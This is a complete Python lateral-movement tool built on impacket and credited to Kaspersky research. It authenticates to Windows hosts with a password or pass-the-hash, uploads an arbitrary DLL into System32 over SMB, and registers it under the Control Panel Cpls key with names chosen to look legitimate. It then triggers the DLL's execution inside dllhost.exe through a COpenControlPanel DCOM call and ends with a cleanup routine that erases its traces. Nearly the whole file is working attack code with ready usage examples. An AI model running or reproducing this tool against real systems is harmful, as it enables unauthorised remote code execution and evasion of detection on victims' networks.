#!/usr/bin/env python3
"""
CPL DCOM Trigger - Lateral Movement Tool

Lateral movement technique using COpenControlPanel DCOM object to load DLLs remotely.
The DLL loads in dllhost.exe (COM Surrogate) without spawning cmd.exe/powershell.exe.

Based on research by Kaspersky (Haidar Kabibo):
https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/

KEY FINDINGS:
- First trigger initializes COpenControlPanel (may not load DLL)
- Subsequent triggers reliably load the DLL
- Both HKCU and HKLM work for remote triggering
- DLL loads in dllhost.exe (COM Surrogate)
- Must terminate dllhost.exe before cleanup (it holds the DLL)

Author: Security Research
"""

import sys
import logging
import argparse
import random
import string
import threading
import time

from impacket import uuid
from impacket.dcerpc.v5 import transport, rrp
from impacket.dcerpc.v5.dcomrt import DCOMConnection, DCOMCALL, IRemUnknown2
from impacket.dcerpc.v5.dcom.oaut import string_to_bin
from impacket.dcerpc.v5.dtypes import LPWSTR, DWORD, NULL
from impacket.smbconnection import SMBConnection
from impacket.uuid import uuidtup_to_bin

logging.basicConfig(level=logging.INFO, format='[%(levelname)s] %(message)s')
logger = logging.getLogger(__name__)

# Constants
KEY_ALL_ACCESS = 0xF003F
REG_EXPAND_SZ = 2

# COM identifiers
CLSID_COpenControlPanel = string_to_bin('06622D85-6856-4460-8DE1-A81921B41C4B')
IID_IOpenControlPanel = uuidtup_to_bin(('D11AD862-66DE-4DF4-BF6C-1F5621996AF1', '0.0'))

# Registry path
CPL_REGISTRY_PATH = 'Software\\Microsoft\\Windows\\CurrentVersion\\Control Panel\\Cpls'

# Default DLL names (verified to NOT exist in Windows)
# These names look legitimate but are not real Windows DLLs
DEFAULT_DLL_NAMES = {
    'hkcu': 'paboressvc.dll',      # Looks like a service component (pa = print/audio)
    'hklm': 'diagsrvc.dll'          # Looks like diagnostics service
}

# Default registry names
DEFAULT_REG_NAMES = {
    'hkcu': 'PrintAssistant',
    'hklm': 'DiagnosticsService'
}


# =============================================================================
# IOpenControlPanel Interface
# =============================================================================

class IOpenControlPanelOpen(DCOMCALL):
    opnum = 3
    structure = (
        ('pszName', LPWSTR),
        ('pszPage', DWORD),
        ('punkSite', DWORD),
    )


class IOpenControlPanel(IRemUnknown2):
    def __init__(self, interface):
        IRemUnknown2.__init__(self, interface)
        self._iid = IID_IOpenControlPanel

    def open(self, cpl_name):
        request = IOpenControlPanelOpen()
        request['pszName'] = cpl_name + '\x00' if cpl_name[-1:] != '\x00' else cpl_name
        request['pszPage'] = 0
        request['punkSite'] = 0
        return self.request(request, iid=self._iid, uuid=self.get_iPid())


# =============================================================================
# CPL Trigger Class
# =============================================================================

class CPLTrigger:
    def __init__(self, target, username, password, domain='', hashes=None):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = ''
        self.nthash = ''
        
        if hashes:
            if ':' in hashes:
                self.lmhash, self.nthash = hashes.split(':')
            else:
                self.nthash = hashes
                
        self.uploaded_path = None
        self.registry_name = None
        self.use_hklm = False
        self.dllhost_pid = None

    def _get_smb(self):
        smb = SMBConnection(self.target, self.target)
        smb.login(self.username, self.password, self.domain,
                  self.lmhash, self.nthash)
        return smb

    def _get_rrp(self):
        binding = f'ncacn_np:{self.target}[\\pipe\\winreg]'
        rpctransport = transport.DCERPCTransportFactory(binding)
        rpctransport.set_credentials(self.username, self.password,
                                     self.domain, self.lmhash, self.nthash)
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(rrp.MSRPC_UUID_RRP)
        return dce

    def kill_dllhost_cpl(self):
        """
        Kill only dllhost.exe processes associated with COpenControlPanel.
        Uses WMI to find and terminate specific dllhost instances by their command line.
        
        COpenControlPanel dllhost has command line containing:
        /Processid:{06622D85-6856-4460-8DE1-A81921B41C4B}
        
        Uses GetObject to get process instance, then calls Terminate method directly.
        No cmd.exe/taskkill spawned - pure WMI method invocation.
        """
        logger.info("[*] Finding COpenControlPanel dllhost.exe processes...")
        
        try:
            from impacket.dcerpc.v5.dcom import wmi
            from impacket.dcerpc.v5.dcomrt import DCOMConnection
            
            dcom = DCOMConnection(
                self.target,
                self.username,
                self.password,
                self.domain,
                self.lmhash,
                self.nthash
            )
            
            iInterface = dcom.CoCreateInstanceEx(
                wmi.CLSID_WbemLevel1Login,
                wmi.IID_IWbemLevel1Login
            )
            iWbemLevel1Login = wmi.IWbemLevel1Login(iInterface)
            iWbemServices = iWbemLevel1Login.NTLMLogin('//./root/cimv2', NULL, NULL)
            iWbemLevel1Login.RemRelease()
            
            # Query for dllhost processes
            query = 'SELECT ProcessId, CommandLine FROM Win32_Process WHERE Name = "dllhost.exe"'
            
            iEnumWbemClassObject = iWbemServices.ExecQuery(query)
            
            # Find COpenControlPanel dllhost PIDs
            pids_to_kill = []
            
            while True:
                try:
                    pEnum = iEnumWbemClassObject.Next(0xffffffff, 1)
                except Exception:
                    break
                    
                if not pEnum:
                    break
                
                record = pEnum[0]
                
                try:
                    pid = record.ProcessId
                    cmdline = str(record.CommandLine) if record.CommandLine else ''
                    
                    # Check for the CLSID in command line
                    clsid_normalized = cmdline.upper().replace('{', '').replace('}', '').replace('-', '')
                    
                    if '06622D8568564460' in clsid_normalized or '06622D85' in cmdline.upper():
                        logger.info(f"[*] Found COpenControlPanel dllhost.exe (PID: {pid})")
                        pids_to_kill.append(pid)
                    else:
                        logger.debug(f"[*] Skipping dllhost.exe (PID: {pid}) - not COpenControlPanel")
                        
                except Exception as e:
                    logger.debug(f"[!] Error processing dllhost: {e}")
                    continue
            
            # Terminate each process using GetObject + Terminate method
            killed_count = 0
            for pid in pids_to_kill:
                try:
                    # Get the specific process instance by Handle (PID)
                    obj_path = f'Win32_Process.Handle="{pid}"'
                    processInstance, _ = iWbemServices.GetObject(obj_path)
                    
                    # Call Terminate method directly on the instance
                    # This works because impacket dynamically creates the method
                    processInstance.Terminate(1)
                    
                    logger.info(f"[+] Terminated dllhost.exe (PID: {pid})")
                    killed_count += 1
                except Exception as e:
                    logger.warning(f"[!] Failed to terminate PID {pid}: {e}")
            
            dcom.disconnect()
            
            if killed_count > 0:
                logger.info(f"[+] Terminated {killed_count} COpenControlPanel dllhost process(es)")
                time.sleep(2)  # Wait for processes to terminate
            else:
                logger.info("[*] No COpenControlPanel dllhost processes found")
                
            return True
            
        except Exception as e:
            logger.warning(f"[!] WMI query failed: {e}")
            logger.warning("[!] You may need to manually terminate dllhost.exe holding the DLL")
            return False

    def upload_dll(self, local_path, remote_name=None, upload_path=None, use_hklm=False):
        r"""
        Upload DLL to target via SMB
        
        Args:
            local_path: Local path to DLL file
            remote_name: Name for the DLL on target (default: based on hive)
            upload_path: Custom upload directory (default: C:\Windows\System32)
            use_hklm: Whether using HKLM (affects default name)
            
        Returns:
            Full remote path where DLL was uploaded
        """
        logger.info(f"[*] Uploading DLL: {local_path}")

        with open(local_path, 'rb') as f:
            dll_data = f.read()
        logger.info(f"[*] DLL size: {len(dll_data)} bytes")

        # Use default name based on hive if not specified
        if not remote_name:
            hive_key = 'hklm' if use_hklm else 'hkcu'
            remote_name = DEFAULT_DLL_NAMES[hive_key]
        elif not remote_name.lower().endswith('.dll'):
            remote_name += '.dll'
        
        # Determine upload directory
        if upload_path:
            # Custom path specified
            if upload_path.endswith('\\'):
                upload_path = upload_path[:-1]
            remote_path = f"{upload_path}\\{remote_name}"
        else:
            # Default to System32
            remote_path = f"C:\\Windows\\System32\\{remote_name}"
        
        # Convert to SMB path
        if remote_path.upper().startswith("C:\\"):
            smb_path = remote_path[3:]  # Remove "C:\"
        else:
            smb_path = remote_path
            remote_path = f"C:\\{smb_path}"

        logger.info(f"[*] Remote path: {remote_path}")

        smb = self._get_smb()
        tid = smb.connectTree("C$")
        fid = smb.createFile(tid, smb_path)
        smb.writeFile(tid, fid, dll_data)
        smb.closeFile(tid, fid)
        smb.disconnectTree(tid)
        smb.close()

        logger.info(f"[+] DLL uploaded successfully")
        self.uploaded_path = remote_path
        return remote_path

    def register_cpl(self, dll_path, name=None, use_hklm=False):
        """
        Register DLL in Control Panel registry
        
        Args:
            dll_path: Full path to DLL on target
            name: Registry value name (default: based on hive)
            use_hklm: Use HKLM instead of HKCU
        """
        # Use default name based on hive if not specified
        if not name:
            hive_key = 'hklm' if use_hklm else 'hkcu'
            name = DEFAULT_REG_NAMES[hive_key]

        self.use_hklm = use_hklm
        self.registry_name = name
        hive = "HKLM" if use_hklm else "HKCU"
        
        logger.info(f"[*] Registering CPL: {hive}\\...\\Cpls\\{name}")
        logger.info(f"[*] Value: {dll_path}")

        dce = self._get_rrp()

        if use_hklm:
            resp = rrp.hOpenLocalMachine(dce)
        else:
            resp = rrp.hOpenCurrentUser(dce)
        hRoot = resp['phKey']

        try:
            resp = rrp.hBaseRegOpenKey(dce, hRoot, CPL_REGISTRY_PATH,
                                       samDesired=KEY_ALL_ACCESS)
            hKey = resp['phkResult']
        except:
            logger.info("[*] Creating registry path...")
            parent_path = 'Software\\Microsoft\\Windows\\CurrentVersion\\Control Panel'
            try:
                resp = rrp.hBaseRegOpenKey(dce, hRoot, parent_path,
                                           samDesired=KEY_ALL_ACCESS)
                hParent = resp['phkResult']
            except:
                base_path = 'Software\\Microsoft\\Windows\\CurrentVersion'
                resp = rrp.hBaseRegOpenKey(dce, hRoot, base_path,
                                           samDesired=KEY_ALL_ACCESS)
                hBase = resp['phkResult']
                resp = rrp.hBaseRegCreateKey(dce, hBase, 'Control Panel')
                hParent = resp['phkResult']
                rrp.hBaseRegCloseKey(dce, hBase)

            resp = rrp.hBaseRegCreateKey(dce, hParent, 'Cpls')
            hKey = resp['phkResult']
            rrp.hBaseRegCloseKey(dce, hParent)

        rrp.hBaseRegSetValue(dce, hKey, name, REG_EXPAND_SZ, dll_path)

        rrp.hBaseRegCloseKey(dce, hKey)
        rrp.hBaseRegCloseKey(dce, hRoot)
        dce.disconnect()

        logger.info(f"[+] Registry entry created")
        return True

    def dcom_test(self, timeout=5):
        """
        Test DCOM connectivity before doing anything else.
        Attempts to create COpenControlPanel instance and checks for errors.
        
        Error codes:
        - 0x800706ba: RPC server unavailable (firewall/DCOM disabled)
        - 0x80070005: Access denied
        - 0x80080005: Server execution failed
        
        Returns:
            True if DCOM is working, False otherwise
        """
        logger.info("[*] Testing DCOM connectivity...")
        
        result = {'success': False, 'error': None, 'error_code': None}
        
        def do_test():
            dcom = None
            try:
                logger.info(f"[*] Connecting to {self.target}...")
                dcom = DCOMConnection(
                    self.target,
                    self.username,
                    self.password,
                    self.domain,
                    self.lmhash,
                    self.nthash,
                    oxidResolver=True
                )
                logger.info("[+] DCOM connection established")
                
                logger.info("[*] Creating COpenControlPanel instance...")
                iInterface = dcom.CoCreateInstanceEx(
                    CLSID_COpenControlPanel,
                    IID_IOpenControlPanel
                )
                logger.info("[+] COpenControlPanel instance created successfully")
                
                # Try to get the interface
                icpanel = IOpenControlPanel(iInterface)
                logger.info("[+] IOpenControlPanel interface obtained")
                
                result['success'] = True
                
            except Exception as e:
                error_str = str(e)
                result['error'] = error_str
                
                # Parse error code
                if '0x800706ba' in error_str.lower():
                    result['error_code'] = '0x800706ba'
                    logger.error("[-] Error 0x800706BA: RPC server unavailable")
                    logger.error("    Possible causes:")
                    logger.error("    - Windows Firewall blocking DCOM/RPC ports")
                    logger.error("    - DCOM is disabled on target")
                    logger.error("    - Target is unreachable on dynamic RPC ports")
                elif '0x80070005' in error_str.lower():
                    result['error_code'] = '0x80070005'
                    logger.error("[-] Error 0x80070005: Access denied")
                    logger.error("    Possible causes:")
                    logger.error("    - Insufficient privileges")
                    logger.error("    - DCOM permissions not configured")
                elif '0x80080005' in error_str.lower():
                    result['error_code'] = '0x80080005'
                    logger.error("[-] Error 0x80080005: Server execution failed")
                    logger.error("    Possible causes:")
                    logger.error("    - COM object not registered")
                    logger.error("    - Server-side COM error")
                else:
                    logger.error(f"[-] DCOM Error: {error_str[:100]}...")
                    
            finally:
                if dcom:
                    try:
                        dcom.disconnect()
                    except:
                        pass
        
        thread = threading.Thread(target=do_test)
        thread.daemon = True
        thread.start()
        thread.join(timeout=timeout)
        
        if thread.is_alive():
            logger.error(f"[-] DCOM test timed out after {timeout}s")
            logger.error("    This usually indicates firewall blocking or network issues")
            return False
        
        if result['success']:
            logger.info("[+] ========================================")
            logger.info("[+] DCOM TEST PASSED!")
            logger.info("[+] ========================================")
            logger.info("[+] COpenControlPanel DCOM object is accessible")
            logger.info("[+] You can proceed with execution")
            return True
        else:
            logger.error("[-] ========================================")
            logger.error("[-] DCOM TEST FAILED!")
            logger.error("[-] ========================================")
            logger.error("[-] Check firewall settings and DCOM configuration")
            return False

    def trigger(self, cpl_name='x', timeout=5):
        """
        Trigger CPL loading via DCOM IOpenControlPanel::Open()
        
        Note: First trigger initializes COpenControlPanel. Subsequent triggers
        reliably load registered CPL DLLs.
        """
        logger.info(f"[*] Triggering via DCOM (timeout={timeout}s)...")

        result = {'success': False, 'error': None}

        def do_trigger():
            dcom = None
            try:
                logger.info(f"[*] Connecting to {self.target}...")
                dcom = DCOMConnection(
                    self.target,
                    self.username,
                    self.password,
                    self.domain,
                    self.lmhash,
                    self.nthash,
                    oxidResolver=True
                )
                logger.info("[+] DCOM connected")

                logger.info("[*] Creating COpenControlPanel instance...")
                iInterface = dcom.CoCreateInstanceEx(
                    CLSID_COpenControlPanel,
                    IID_IOpenControlPanel
                )
                logger.info("[+] Got IOpenControlPanel interface")

                icpanel = IOpenControlPanel(iInterface)

                logger.info(f"[*] Calling Open('{cpl_name}')...")
                resp = icpanel.open(cpl_name)
                logger.info(f"[+] Response: {resp}")
                result['success'] = True

            except Exception as e:
                result['error'] = str(e)
            finally:
                if dcom:
                    try:
                        dcom.disconnect()
                    except:
                        pass

        thread = threading.Thread(target=do_trigger)
        thread.daemon = True
        thread.start()
        thread.join(timeout=timeout)

        if thread.is_alive():
            logger.info(f"[*] Call timed out after {timeout}s (expected)")
        elif result['error']:
            logger.info(f"[*] Call returned: {result['error'][:60]}...")
        
        logger.info(f"[+] Trigger sent!")
        return True

    def cleanup_registry(self, reg_name=None, use_hklm=None):
        """Remove registry entry"""
        name = reg_name or self.registry_name
        hklm = use_hklm if use_hklm is not None else self.use_hklm
        
        if not name:
            logger.warning("[!] No registry name specified")
            return False
            
        hive = "HKLM" if hklm else "HKCU"
        logger.info(f"[*] Removing registry entry: {hive}\\...\\Cpls\\{name}")
        
        try:
            dce = self._get_rrp()
            if hklm:
                resp = rrp.hOpenLocalMachine(dce)
            else:
                resp = rrp.hOpenCurrentUser(dce)
            hRoot = resp['phKey']
            
            resp = rrp.hBaseRegOpenKey(dce, hRoot, CPL_REGISTRY_PATH,
                                       samDesired=KEY_ALL_ACCESS)
            hKey = resp['phkResult']
            
            rrp.hBaseRegDeleteValue(dce, hKey, name)
            
            rrp.hBaseRegCloseKey(dce, hKey)
            rrp.hBaseRegCloseKey(dce, hRoot)
            dce.disconnect()
            
            logger.info(f"[+] Registry entry removed")
            return True
        except Exception as e:
            logger.error(f"[-] Failed to remove registry entry: {e}")
            return False

    def cleanup_file(self, file_path=None):
        """Delete uploaded DLL"""
        path = file_path or self.uploaded_path
        
        if not path:
            logger.warning("[!] No file path specified")
            return False
            
        logger.info(f"[*] Deleting file: {path}")
        
        try:
            if path.upper().startswith("C:\\"):
                smb_path = path[3:]
            else:
                smb_path = path
                
            smb = self._get_smb()
            smb.deleteFile("C$", smb_path)
            smb.close()
            
            logger.info(f"[+] File deleted")
            return True
        except Exception as e:
            logger.error(f"[-] Failed to delete file: {e}")
            return False

    def cleanup(self, registry=True, file=True, reg_name=None, file_path=None, use_hklm=None):
        """
        Cleanup registry entry and/or uploaded file.
        Kills only COpenControlPanel dllhost.exe to release file handle.
        
        Args:
            registry: Remove registry entry
            file: Delete uploaded DLL
            reg_name: Registry name (uses stored value if not specified)
            file_path: File path (uses stored value if not specified)
            use_hklm: Use HKLM (uses stored value if not specified)
        """
        logger.info("[*] Running cleanup...")
        
        # First, kill COpenControlPanel dllhost.exe to release file handles
        if file:
            self.kill_dllhost_cpl()
        
        success = True
        if registry:
            if not self.cleanup_registry(reg_name, use_hklm):
                success = False
        if file:
            if not self.cleanup_file(file_path):
                success = False
                
        return success

    def execute(self, dll_path=None, remote_name=None, upload_path=None, reg_name=None, 
                use_hklm=False, timeout=5, init=False):
        r"""
        Full execution chain: upload DLL, register, trigger
        
        Args:
            dll_path: Local path to DLL file
            remote_name: Name for DLL (default: based on hive)
            upload_path: Custom upload directory (default: C:\Windows\System32)
            reg_name: Registry value name (default: based on hive)
            use_hklm: Use HKLM instead of HKCU
            timeout: Timeout for DCOM call in seconds
            init: Run init trigger first (for first-time setup)
        """
        try:
            # Init trigger if requested (first time setup)
            if init:
                logger.info("[*] Running init trigger (first-time setup)...")
                self.trigger(timeout=timeout)
                time.sleep(1)

            # Upload DLL
            if dll_path:
                remote_path = self.upload_dll(dll_path, remote_name, upload_path, use_hklm)
            else:
                logger.error("[-] Must specify DLL file with -f")
                return False

            # Register in Control Panel Cpls
            self.register_cpl(remote_path, reg_name, use_hklm)

            # Trigger via DCOM
            self.trigger(timeout=timeout)

            logger.info("")
            logger.info("[+] ========================================")
            logger.info("[+] EXECUTION COMPLETE!")
            logger.info("[+] ========================================")
            logger.info(f"[+] DLL Path: {remote_path}")
            logger.info(f"[+] Registry: {'HKLM' if use_hklm else 'HKCU'}\\...\\Cpls\\{self.registry_name}")
            logger.info(f"[+] Process:  dllhost.exe (COM Surrogate)")
            return True

        except Exception as e:
            logger.error(f"[-] Execution failed: {e}")
            import traceback
            traceback.print_exc()
            return False

    def trigger_only(self, timeout=5):
        """Just trigger (assumes DLL already registered)"""
        return self.trigger(timeout=timeout)

    def cleanup_only(self, reg_name=None, clean_path=None, upload_path=None, use_hklm=False,
                     cleanup_registry=True, cleanup_file=True):
        """
        Standalone cleanup operation
        
        Args:
            reg_name: Registry value name to delete
            clean_path: File path to delete (overrides default)
            upload_path: Upload directory used (to construct default path)
            use_hklm: Use HKLM instead of HKCU
            cleanup_registry: Whether to cleanup registry
            cleanup_file: Whether to cleanup file
        """
        # Set defaults based on hive if not specified
        if not reg_name:
            hive_key = 'hklm' if use_hklm else 'hkcu'
            reg_name = DEFAULT_REG_NAMES[hive_key]
            
        if not clean_path:
            hive_key = 'hklm' if use_hklm else 'hkcu'
            dll_name = DEFAULT_DLL_NAMES[hive_key]
            if upload_path:
                if upload_path.endswith('\\'):
                    upload_path = upload_path[:-1]
                clean_path = f"{upload_path}\\{dll_name}"
            else:
                clean_path = f"C:\\Windows\\System32\\{dll_name}"
            
        self.registry_name = reg_name
        self.uploaded_path = clean_path
        self.use_hklm = use_hklm
        
        return self.cleanup(
            registry=cleanup_registry,
            file=cleanup_file
        )


def main():
    banner = """
╔════════════════════════════════════════════════════════════════════╗
║              CPL DCOM Trigger - Lateral Movement                   ║
║                                                                    ║
║  Technique: COpenControlPanel DCOM Object Abuse                    ║
║  Process:   DLL loads in dllhost.exe (COM Surrogate)               ║
║  Registry:  HKCU or HKLM\\...\\Control Panel\\Cpls                   ║
║                                                                    ║
║  Default DLL names:                                                ║
║    HKCU: paboressvc.dll   (Registry: PrintAssistant)               ║
║    HKLM: diagsrvc.dll     (Registry: DiagnosticsService)           ║
║                                                                    ║
║  Based on Kaspersky research by Haidar Kabibo                      ║
╚════════════════════════════════════════════════════════════════════╝
"""
    print(banner)

    parser = argparse.ArgumentParser(
        description='CPL DCOM Trigger for Lateral Movement',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Test DCOM connectivity first (recommended before execution)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' --dcom-test
  
  # Basic execution (HKCU, default names, uploads to System32)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll
  
  # Use HKLM with default names
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll --hklm
  
  # Custom DLL name
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll -n customsvc.dll
  
  # Custom upload path (not System32)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll --upload-path 'C:\\ProgramData'
  
  # With NTLM hash (pass-the-hash)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -H :NTHASH -f payload.dll
  
  # First time setup (init trigger)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll --init
  
  # Trigger only (DLL already registered)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' --trigger-only
  
  # Execute with cleanup after
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll --cleanup
  
  # Cleanup only (using default names)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' --cleanup-only
  
  # Cleanup only with custom path
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' --cleanup-only --clean-path 'C:\\ProgramData\\evil.dll' --reg-name MyEntry
'''
    )
    
    # Required arguments
    parser.add_argument('-i', '--target', required=True, help='Target IP address')
    parser.add_argument('-u', '--username', required=True, help='Username')
    
    # Authentication (one required)
    auth_group = parser.add_argument_group('Authentication')
    auth_group.add_argument('-p', '--password', help='Password')
    auth_group.add_argument('-H', '--hashes', help='NTLM hashes (LMHASH:NTHASH or :NTHASH)')
    
    # Optional arguments
    parser.add_argument('-d', '--domain', default='', help='Domain name')
    parser.add_argument('-f', '--file', help='Local DLL file to upload')
    parser.add_argument('-n', '--name', help='Name for DLL file (default: paboressvc.dll/diagsrvc.dll)')
    parser.add_argument('--reg-name', help='Registry value name (default: PrintAssistant/DiagnosticsService)')
    parser.add_argument('--upload-path', help='Custom upload directory (default: C:\\Windows\\System32)')
    
    # Options
    options_group = parser.add_argument_group('Options')
    options_group.add_argument('--hklm', action='store_true', 
                               help='Use HKLM instead of HKCU (default: HKCU)')
    options_group.add_argument('--init', action='store_true',
                               help='Run init trigger first (for first-time setup)')
    options_group.add_argument('--trigger-only', action='store_true',
                               help='Only trigger (skip upload/register)')
    options_group.add_argument('--dcom-test', action='store_true',
                               help='Test DCOM connectivity before execution')
    options_group.add_argument('--timeout', type=int, default=5,
                               help='DCOM call timeout in seconds (default: 5)')
    
    # Cleanup options
    cleanup_group = parser.add_argument_group('Cleanup')
    cleanup_group.add_argument('--cleanup', action='store_true',
                               help='Cleanup registry and file after execution')
    cleanup_group.add_argument('--cleanup-only', action='store_true',
                               help='Only cleanup (no execution)')
    cleanup_group.add_argument('--cleanup-registry', action='store_true',
                               help='Cleanup registry entry only')
    cleanup_group.add_argument('--cleanup-file', action='store_true',
                               help='Cleanup uploaded file only')
    cleanup_group.add_argument('--clean-path', help='File path to cleanup (overrides default)')
    
    # Other
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')

    args = parser.parse_args()

    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)

    # Validate authentication
    if not args.password and not args.hashes:
        logger.error("[-] Must specify -p/--password or -H/--hashes")
        sys.exit(1)

    # Validate arguments based on mode
    if not args.trigger_only and not args.cleanup_only and not args.dcom_test and not args.file:
        logger.error("[-] Must specify -f/--file, --trigger-only, --cleanup-only, or --dcom-test")
        sys.exit(1)

    # Create trigger instance
    trigger = CPLTrigger(
        target=args.target,
        username=args.username,
        password=args.password or '',
        domain=args.domain,
        hashes=args.hashes
    )

    success = False
    
    try:
        if args.dcom_test:
            # DCOM test only
            success = trigger.dcom_test(timeout=args.timeout)
            
        elif args.cleanup_only:
            # Cleanup only mode
            do_reg = not args.cleanup_file  # If only file specified, skip registry
            do_file = not args.cleanup_registry  # If only registry specified, skip file
            if not args.cleanup_file and not args.cleanup_registry:
                do_reg = do_file = True  # Default: both
                
            success = trigger.cleanup_only(
                reg_name=args.reg_name,
                clean_path=args.clean_path,
                upload_path=args.upload_path,
                use_hklm=args.hklm,
                cleanup_registry=do_reg,
                cleanup_file=do_file
            )
            
        elif args.trigger_only:
            # Just trigger
            success = trigger.trigger_only(timeout=args.timeout)
            
        else:
            # Full execution
            success = trigger.execute(
                dll_path=args.file,
                remote_name=args.name,
                upload_path=args.upload_path,
                reg_name=args.reg_name,
                use_hklm=args.hklm,
                timeout=args.timeout,
                init=args.init
            )

            # Cleanup if requested after execution
            if success and args.cleanup:
                logger.info("")
                logger.info("[*] Waiting 3 seconds before cleanup...")
                time.sleep(3)
                trigger.cleanup(registry=True, file=True)

    except KeyboardInterrupt:
        logger.info("\n[!] Interrupted")
        success = False
    except Exception as e:
        logger.error(f"[-] Error: {e}")
        import traceback
        traceback.print_exc()
        success = False

    sys.exit(0 if success else 1)


if __name__ == '__main__':
    main()